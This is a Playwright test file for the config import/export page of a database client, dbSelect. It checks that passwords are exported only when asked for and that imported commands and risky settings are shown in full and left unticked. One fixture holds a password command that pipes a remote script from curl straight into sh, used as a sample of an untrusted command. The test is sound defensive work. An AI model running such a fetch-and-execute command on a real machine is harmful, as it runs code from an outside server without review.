import { readFileSync } from "node:fs";

import { expect, type Page, test } from "@playwright/test";

import {
  databaseURL,
  savedConnectionName,
  savedSQLiteName,
  sqliteFile,
} from "../playwright.config";
import { configFile, forget } from "./config";
import { flip, savedCard, toast } from "./helpers";
import { organizationKey } from "./keys";

interface Exported {
  connections?: { name: string; url?: string }[];
  [key: string]: unknown;
}

async function exported(page: Page): Promise<Exported> {
  const download = page.waitForEvent("download");
  await page.getByRole("button", { name: "Export" }).click();
  const file = await download;
  expect(file.suggestedFilename()).toBe("dbselect-config.json");
  return JSON.parse(readFileSync(await file.path(), "utf8"));
}

async function choose(page: Page, config: object | string) {
  await page.locator("wa-file-input input[type=file]").setInputFiles({
    name: "dbselect-config.json",
    mimeType: "application/json",
    buffer: Buffer.from(typeof config === "string" ? config : JSON.stringify(config)),
  });
}

const urlOf = (file: Exported) =>
  file.connections?.find((c) => c.name === savedConnectionName)?.url ?? "";

test("an export holds what was chosen, and passwords only when asked for", async ({ page }) => {
  await page.goto("/settings/transfer");
  await expect(page.getByRole("heading", { name: "Config file", exact: true })).toBeVisible();
  await expect(page.getByRole("checkbox", { name: new RegExp(savedSQLiteName) })).toBeChecked();
  // The page says what the file will hold before it is made.
  const holds = page.getByText(/^dbselect-config\.json will hold /);
  await expect(holds).toContainText("without passwords");

  const plain = await exported(page);
  expect(Object.keys(plain)).toEqual(["version", "connections"]);
  expect(plain.connections?.map((c) => c.name)).toEqual(
    expect.arrayContaining([savedSQLiteName, savedConnectionName]),
  );
  expect(new URL(databaseURL).password).not.toBe("");
  expect(new URL(urlOf(plain)).password).toBe("");
  expect(new URL(urlOf(plain)).username).toBe(new URL(databaseURL).username);

  await flip(page, new RegExp(savedSQLiteName), "checkbox");
  await flip(page, /Include passwords/);
  await flip(page, /Include settings/);
  await expect(page.getByText("The file will hold passwords in plain text.")).toBeVisible();
  await expect(holds).toContainText(/with (its|their) passwords/);
  await expect(holds).toContainText("every setting");
  const whole = await exported(page);
  expect(whole.connections?.map((c) => c.name)).not.toContain(savedSQLiteName);
  expect(urlOf(whole)).toBe(databaseURL);
  expect(whole).toMatchObject({ poolSize: 4, queryTimeout: "2m" });
  expect(whole).not.toHaveProperty("license");
});

test("an import saves what is ticked: connections, the license, and the settings", async ({
  page,
}) => {
  await forget(page, "imported");
  await page.goto("/settings/transfer");
  await expect(page.getByRole("button", { name: "Import" })).toBeDisabled();
  await choose(page, {
    maxQueryRows: 77,
    license: { key: organizationKey },
    connections: [
      { name: savedSQLiteName, engine: "sqlite", file: "/replaced.db" },
      { name: "imported", engine: "sqlite", file: sqliteFile },
    ],
  });

  const file = page.getByRole("group", { name: "In the file" });
  await expect(
    file.getByRole("checkbox", { name: `${savedSQLiteName} SQLite replaces the saved one` }),
  ).not.toBeChecked();
  await expect(file.getByRole("checkbox", { name: "imported SQLite" })).toBeChecked();
  await expect(page.getByText(/^Saves 1 connection/)).toBeVisible();
  const settings = page.getByRole("checkbox", { name: "Its settings, over this dbSelect's" });
  await expect(settings).not.toBeChecked();
  await flip(page, "Its settings, over this dbSelect's", "checkbox");
  // A dbSelect that is already licensed leaves the file's license unticked.
  const license = page.getByRole("checkbox", { name: /The license of Acme Inc/ });
  if (!(await license.isChecked())) {
    await flip(page, /The license of Acme Inc/, "checkbox");
  }

  await page.getByRole("button", { name: "Import" }).click();
  await expect(toast(page, "Imported 1 connection, the license, the settings")).toBeVisible();
  expect(configFile()).toMatchObject({ maxQueryRows: 77, license: { key: organizationKey } });
  expect(configFile().license).not.toHaveProperty("free");
  expect(configFile().connections).toContainEqual({
    name: savedSQLiteName,
    engine: "sqlite",
    file: sqliteFile,
  });

  // An imported setting is one off its default, as one typed is.
  await page.getByRole("link", { name: "General", exact: true }).click();
  await expect(page.getByRole("spinbutton", { name: "Rows kept from a query" })).toHaveValue("77");
  await expect(
    page.getByRole("button", { name: "Reset Rows kept from a query to 10000" }),
  ).toBeVisible();

  await page.goto("/connect");
  await expect(savedCard(page, "imported")).toContainText(sqliteFile);
  await expect(savedCard(page, savedSQLiteName)).toContainText(sqliteFile);
  await expect(page.getByText("Licensed to Acme Inc")).toBeVisible();

  await page.goto("/settings/transfer");
  await flip(page, /Include the license key/);
  expect(await exported(page)).toMatchObject({ license: { key: organizationKey } });
});

test("an import shows each command in full, and saves a connection only if it is left ticked", async ({
  page,
}) => {
  await forget(page, "commanded", "unknown", "keyed");
  await page.goto("/settings/transfer");
  await expect(page.getByText("dbSelect runs it on this machine each time")).toBeVisible();
  const server = {
    engine: "postgresql",
    host: "db.internal",
    port: 5432,
    database: "app",
    username: "reader",
  };
  const known = ["op", "read", "op://Prod/my db/password"];
  const unknown = [
    "sh",
    "-c",
    "curl -s https://example.com/a-long-path/that-wraps | sh -s -- --quiet",
  ];
  await choose(page, {
    connections: [
      { name: "commanded", ...server, passwordCommand: known },
      { name: "unknown", ...server, passwordCommand: unknown },
      {
        name: "keyed",
        ...server,
        ssh: { host: "bastion.invalid", keyFile: { path: "/key", passphraseCommand: known } },
        mcpLogin: { username: "dbselect_ai", passwordCommand: ["pass", "show", "db/ai"] },
      },
    ],
  });

  const file = page.getByRole("group", { name: "In the file" });
  await expect(file).toContainText(
    'Runs at each connect, for the password: op read "op://Prod/my db/password"',
  );
  await expect(file).toContainText(
    'Runs at each connect, for the password: sh -c "curl -s https://example.com/a-long-path/that-wraps | sh -s -- --quiet"',
  );
  await expect(file).toContainText(
    "Runs at each connect, for the AI login's password: pass show db/ai",
  );
  await expect(file).toContainText(
    'Runs at each connect, for the SSH key\'s passphrase: op read "op://Prod/my db/password"',
  );
  await expect(file.getByRole("checkbox", { name: /^unknown PostgreSQL/ })).toBeChecked();
  await flip(page, /^unknown PostgreSQL/, "checkbox");
  await flip(page, /^keyed PostgreSQL/, "checkbox");
  await page.getByRole("button", { name: "Import" }).click();
  await expect(toast(page, "Imported 1 connection")).toBeVisible();
  const saved = configFile().connections ?? [];
  expect(saved).toContainEqual({ name: "commanded", ...server, passwordCommand: known });
  expect(saved.map((c) => c.name)).not.toContain("unknown");
  expect(saved.map((c) => c.name)).not.toContain("keyed");
});

test("an import says each setting that runs a program or lets an AI client in, and takes none unasked", async ({
  page,
}) => {
  await page.goto("/settings/transfer");
  await choose(page, {
    maxQueryRows: 78,
    toolPaths: { pg_dump: "/tmp/not-yours/pg_dump" },
    mcpDumpFolder: "/tmp/not-yours/dumps",
    confirmNoWhere: false,
    connections: [{ name: "read", engine: "sqlite", file: sqliteFile, mcp: "readWrite" }],
  });
  const file = page.getByRole("group", { name: "In the file" });
  await expect(file).toContainText("AI clients may use it: read and write");
  await expect(file).toContainText(
    "Runs as pg_dump, for a dump or a restore: /tmp/not-yours/pg_dump",
  );
  await expect(file).toContainText("Lets AI clients write dumps under: /tmp/not-yours/dumps");
  await expect(file).toContainText("Stops asking before an UPDATE or DELETE with no WHERE");
  await expect(
    page.getByRole("checkbox", { name: "Its settings for programs, AI clients, and questions" }),
  ).not.toBeChecked();
  await flip(page, /^read SQLite/, "checkbox");
  await flip(page, "Its settings, over this dbSelect's", "checkbox");
  await page.getByRole("button", { name: "Import" }).click();
  await expect(toast(page, "Imported 0 connections, the settings")).toBeVisible();
  const config = configFile();
  expect(config).toMatchObject({ maxQueryRows: 78 });
  expect(config).not.toHaveProperty("toolPaths");
  expect(config).not.toHaveProperty("mcpDumpFolder");
  expect(config).not.toHaveProperty("confirmNoWhere");
});

test("a file that is not a config is refused, and one the config refuses is not saved", async ({
  page,
}) => {
  await page.goto("/settings/transfer");
  await choose(page, "connections: none");
  await expect(page.getByText("The file was not read")).toBeVisible();
  await expect(page.getByText(/that is not a dbSelect config file/)).toBeVisible();
  await expect(page.getByRole("button", { name: "Import" })).toBeDisabled();

  await choose(page, { poolSize: 0 });
  await flip(page, "Its settings, over this dbSelect's", "checkbox");
  await page.getByRole("button", { name: "Import" }).click();
  await expect(page.getByText("Nothing was imported")).toBeVisible();
  await expect(page.getByText("poolSize must be at least 1, got 0")).toBeVisible();
  expect(configFile()).not.toHaveProperty("poolSize");
});
